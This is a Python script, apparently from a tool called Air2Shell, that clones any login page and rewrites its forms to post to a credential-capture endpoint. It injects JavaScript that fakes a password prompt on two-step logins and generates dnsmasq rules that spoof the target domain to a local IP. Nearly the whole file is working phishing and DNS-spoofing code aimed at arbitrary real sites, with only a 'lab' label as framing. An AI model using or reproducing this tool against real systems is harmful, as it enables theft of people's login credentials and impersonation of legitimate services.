#!/usr/bin/env python3
"""
site_cloner.py - Dynamic Web Page Cloner & DNS Injection Pipeline for Air2Shell.
Fetches any target web portal, inlines styles/assets, rewrites <form> actions
to Air2Shell's credential capture endpoint (/api/dns/submit), and updates
local DNS spoofing rules dynamically.
"""

import os
import sys
import re
import time
import base64
import ssl
import urllib.parse
import urllib.request
import urllib.error
from typing import Dict, Any, Optional, Tuple

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
LAB_ROOT = os.path.abspath(os.path.join(SCRIPT_DIR, ".."))
OUTPUT_DIR = os.path.join(LAB_ROOT, "outputs", "dns")

USER_AGENT = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36"


def _make_absolute(base_url: str, link: str) -> str:
    """Resolve a relative URL against base_url cleanly."""
    return urllib.parse.urljoin(base_url, link.strip())


def clone_target_url(
    url: str,
    target_domain: Optional[str] = None,
    lab_root: str = LAB_ROOT,
    timeout: float = 8.0
) -> Dict[str, Any]:
    """
    Clones a target URL, rewrites forms for credential capture,
    and stages it for DNS spoofing.
    """
    if not url.startswith(("http://", "https://")):
        url = "http://" + url

    parsed = urllib.parse.urlparse(url)
    domain = (target_domain or parsed.netloc.split(":")[0]).lower().strip()
    if not domain:
        return {"ok": False, "error": "Invalid target URL or domain"}

    out_dir = os.path.join(lab_root, "outputs", "dns")
    os.makedirs(out_dir, exist_ok=True)
    out_file = os.path.join(out_dir, "cloned_portal.html")

    headers = {
        "User-Agent": USER_AGENT,
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.5",
    }

    try:
        req = urllib.request.Request(url, headers=headers)
        ssl_ctx = ssl._create_unverified_context()
        with urllib.request.urlopen(req, timeout=timeout, context=ssl_ctx) as resp:
            content_type = resp.headers.get("Content-Type", "")
            raw_data = resp.read()
            # Handle encoding
            charset = "utf-8"
            if "charset=" in content_type:
                charset = content_type.split("charset=")[-1].split(";")[0].strip()
            try:
                html = raw_data.decode(charset, errors="replace")
            except Exception:
                html = raw_data.decode("utf-8", errors="replace")
    except Exception as e:
        return {"ok": False, "error": f"Failed to fetch target URL: {e}"}

    # Extract Page Title & Base Href
    title_match = re.search(r"<title[^>]*>(.*?)</title>", html, re.IGNORECASE | re.DOTALL)
    page_title = title_match.group(1).strip() if title_match else domain

    base_match = re.search(r'<base[^>]+href=[\"\']([^\"\']+)[\"\']', html, re.IGNORECASE)
    effective_base_url = urllib.parse.urljoin(url, base_match.group(1).strip()) if base_match else url

    # Rewrite all asset URLs (CSS, Images, Scripts) to absolute URLs
    def _fix_src_href(match):
        attr = match.group(1)
        val = match.group(2)
        if val.startswith(("data:", "javascript:", "#")):
            return match.group(0)
        abs_url = _make_absolute(effective_base_url, val)
        return f'{attr}="{abs_url}"'

    # Fix relative href and src attributes
    html = re.sub(r'\b(src|href)=["\']([^"\']+)["\']', _fix_src_href, html, flags=re.IGNORECASE)

    # Detect Login Flow (Single-Step vs Two-Step)
    has_pwd = bool(re.search(r'<input[^>]+type=["\']password["\']', html, re.IGNORECASE) or ("type=\"password\"" in html.lower()) or ("type='password'" in html.lower()))
    flow_type = "SINGLE_STEP (Email + Password)" if has_pwd else "TWO_STEP_ADAPTED (Email -> Password Stepper Injected)"

    # Rewrite Forms for Credential Capture
    form_count = 0
    ts_now = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())

    def _rewrite_form(match):
        nonlocal form_count
        form_count += 1
        tag = match.group(0)
        # Strip existing action and method
        tag = re.sub(r'\s+action=["\'][^"\']*["\']', '', tag, flags=re.IGNORECASE)
        tag = re.sub(r'\s+method=["\'][^"\']*["\']', '', tag, flags=re.IGNORECASE)
        # Replace opening form tag with local capture endpoint
        new_tag = f'{tag[:-1]} action="/api/dns/submit" method="POST">\n'
        # Inject hidden tracking fields
        new_tag += f'  <input type="hidden" name="_air2shell_cloned_domain" value="{domain}">\n'
        new_tag += f'  <input type="hidden" name="_air2shell_source_url" value="{url}">\n'
        new_tag += f'  <input type="hidden" name="_air2shell_capture_time" value="{ts_now}">\n'
        return new_tag

    html = re.sub(r'<form\b[^>]*>', _rewrite_form, html, flags=re.IGNORECASE)

    # Injected tactical banner script (shows clean notice on successful submit instead of 404)
    adaptive_stepper_script = '''
    <!-- AIR2SHELL ADAPTIVE LOGIN STEPPER (Handles Single-Step & Two-Step Flows) -->
    <style>
    ._air2shell_badge {
      display: inline-flex;
      align-items: center;
      gap: 6px;
      padding: 4px 10px;
      background: rgba(0, 0, 0, 0.05);
      border: 1px solid rgba(0, 0, 0, 0.15);
      border-radius: 16px;
      font-size: 13px;
      margin-bottom: 12px;
      color: inherit;
    }
    ._air2shell_pwd_wrap {
      animation: _air2shell_fade_in 0.35s cubic-bezier(0.2, 0, 0, 1) forwards;
    }
    @keyframes _air2shell_fade_in {
      from { opacity: 0; transform: translateY(-8px); }
      to { opacity: 1; transform: translateY(0); }
    }
    </style>
    <script>
    document.addEventListener("DOMContentLoaded", function() {
      var forms = document.querySelectorAll("form");
      if (!forms.length) return;

      forms.forEach(function(form) {
        var pwdInput = form.querySelector('input[type="password"]');
        var userInputs = form.querySelectorAll('input:not([type="hidden"]):not([type="submit"]):not([type="button"]):not([type="checkbox"]):not([type="radio"]):not([type="password"])');
        var submitBtn = form.querySelector('button[type="submit"], input[type="submit"], button:not([type])');

        // Case 1: Two-Step Login Detected (Only email/username exists, NO password field)
        if (!pwdInput && userInputs.length > 0) {
          var emailInput = userInputs[0];
          var currentStep = 1;

          // Build Adaptive Password Container matching original field styles
          var pwdContainer = document.createElement("div");
          pwdContainer.id = "_air2shell_step2";
          pwdContainer.className = "_air2shell_pwd_wrap";
          pwdContainer.style.display = "none";
          pwdContainer.style.marginTop = "10px";

          var newPwd = document.createElement("input");
          newPwd.type = "password";
          newPwd.name = "password";
          newPwd.placeholder = "Enter your password";
          newPwd.required = true;
          newPwd.autocomplete = "current-password";

          // Copy styles and class attributes from email field
          if (emailInput.className) newPwd.className = emailInput.className;
          if (emailInput.style.cssText) newPwd.style.cssText = emailInput.style.cssText;
          newPwd.style.boxSizing = "border-box";
          newPwd.style.width = emailInput.style.width || "100%";

          pwdContainer.appendChild(newPwd);
          emailInput.parentNode.insertBefore(pwdContainer, emailInput.nextSibling);

          function advanceToStep2(e) {
            var val = (emailInput.value || "").trim();
            if (!val) {
              emailInput.focus();
              return;
            }
            if (e) {
              e.preventDefault();
              e.stopPropagation();
            }

            currentStep = 2;
            emailInput.style.opacity = "0.75";
            emailInput.readOnly = true;

            pwdContainer.style.display = "block";
            setTimeout(function() { newPwd.focus(); }, 50);

            if (submitBtn) {
              if (submitBtn.tagName === "INPUT") submitBtn.value = "Sign in";
              else submitBtn.textContent = "Sign in";
            }
          }

          emailInput.addEventListener("keydown", function(e) {
            if (e.key === "Enter" && currentStep === 1) {
              advanceToStep2(e);
            }
          });

          if (submitBtn) {
            submitBtn.addEventListener("click", function(e) {
              if (currentStep === 1) {
                advanceToStep2(e);
              }
            }, true);
          }
        }

        // Case 2: Hidden Password Field (already in DOM but toggled via classes/display)
        if (pwdInput && (pwdInput.offsetParent === null || pwdInput.style.display === "none")) {
          var currentStep = 1;
          var emailInput = userInputs[0];
          if (submitBtn) {
            submitBtn.addEventListener("click", function(e) {
              if (currentStep === 1 && (!pwdInput.value)) {
                e.preventDefault();
                currentStep = 2;
                pwdInput.style.display = "block";
                if (pwdInput.parentElement) pwdInput.parentElement.style.display = "block";
                pwdInput.focus();
              }
            }, true);
          }
        }

        // On Final Submit: Show smooth authenticating state
        form.addEventListener("submit", function() {
          if (submitBtn) {
            submitBtn.disabled = true;
            if (submitBtn.tagName === "INPUT") submitBtn.value = "Verifying...";
            else submitBtn.textContent = "Verifying...";
          }
        });
      });
    });
    </script>
'''
    if "</body>" in html:
        html = html.replace("</body>", f"{adaptive_stepper_script}\n</body>")
    else:
        html += adaptive_stepper_script

    # Write Cloned Portal
    with open(out_file, "w", encoding="utf-8") as f:
        f.write(html)

    # Generate DNS Hosts Entry for dnsmasq
    hosts_file = os.path.join(out_dir, "cloned_hosts.conf")
    dns_local_ip = "192.168.1.1" # Default lab IP, overridden by config if present
    cfg_file = os.path.join(lab_root, "config.env")
    if os.path.isfile(cfg_file):
        try:
            with open(cfg_file, "r", encoding="utf-8") as cf:
                for line in cf:
                    if line.startswith("DNS_LOCAL_IP="):
                        dns_local_ip = line.split("=", 1)[1].strip().strip('"').strip("'")
        except Exception:
            pass

    with open(hosts_file, "w", encoding="utf-8") as hf:
        hf.write(f"# Air2Shell Cloned DNS Spoof Mapping\n")
        hf.write(f"{dns_local_ip} {domain}\n")
        if not domain.startswith("www."):
            hf.write(f"{dns_local_ip} www.{domain}\n")

    return {
        "ok": True,
        "url": url,
        "domain": domain,
        "title": page_title,
        "file_path": out_file,
        "hosts_file": hosts_file,
        "forms_rewritten": form_count,
        "flow_type": flow_type,
        "has_password_field": has_pwd,
        "bytes_saved": len(html),
        "target_ip": dns_local_ip,
        "timestamp": ts_now,
    }


def main():
    if len(sys.argv) < 2:
        print("Usage: python3 site_cloner.py <URL> [TARGET_DOMAIN]")
        sys.exit(1)

    target_url = sys.argv[1]
    target_dom = sys.argv[2] if len(sys.argv) > 2 else None

    print(f"[*] Air2Shell Dynamic Site Cloner targeting: {target_url}")
    result = clone_target_url(target_url, target_dom)
    if result.get("ok"):
        print(f"[+] SUCCESS! Cloned '{result['title']}' for domain '{result['domain']}'")
        print(f"[+] Cloned File: {result['file_path']} ({result['bytes_saved']} bytes)")
        print(f"[+] Rewrote {result['forms_rewritten']} form(s) to /api/dns/submit")
        print(f"[+] DNS Spoof Rule: {result['target_ip']} -> {result['domain']}")
    else:
        print(f"[-] ERROR: {result.get('error')}")
        sys.exit(1)


if __name__ == "__main__":
    main()
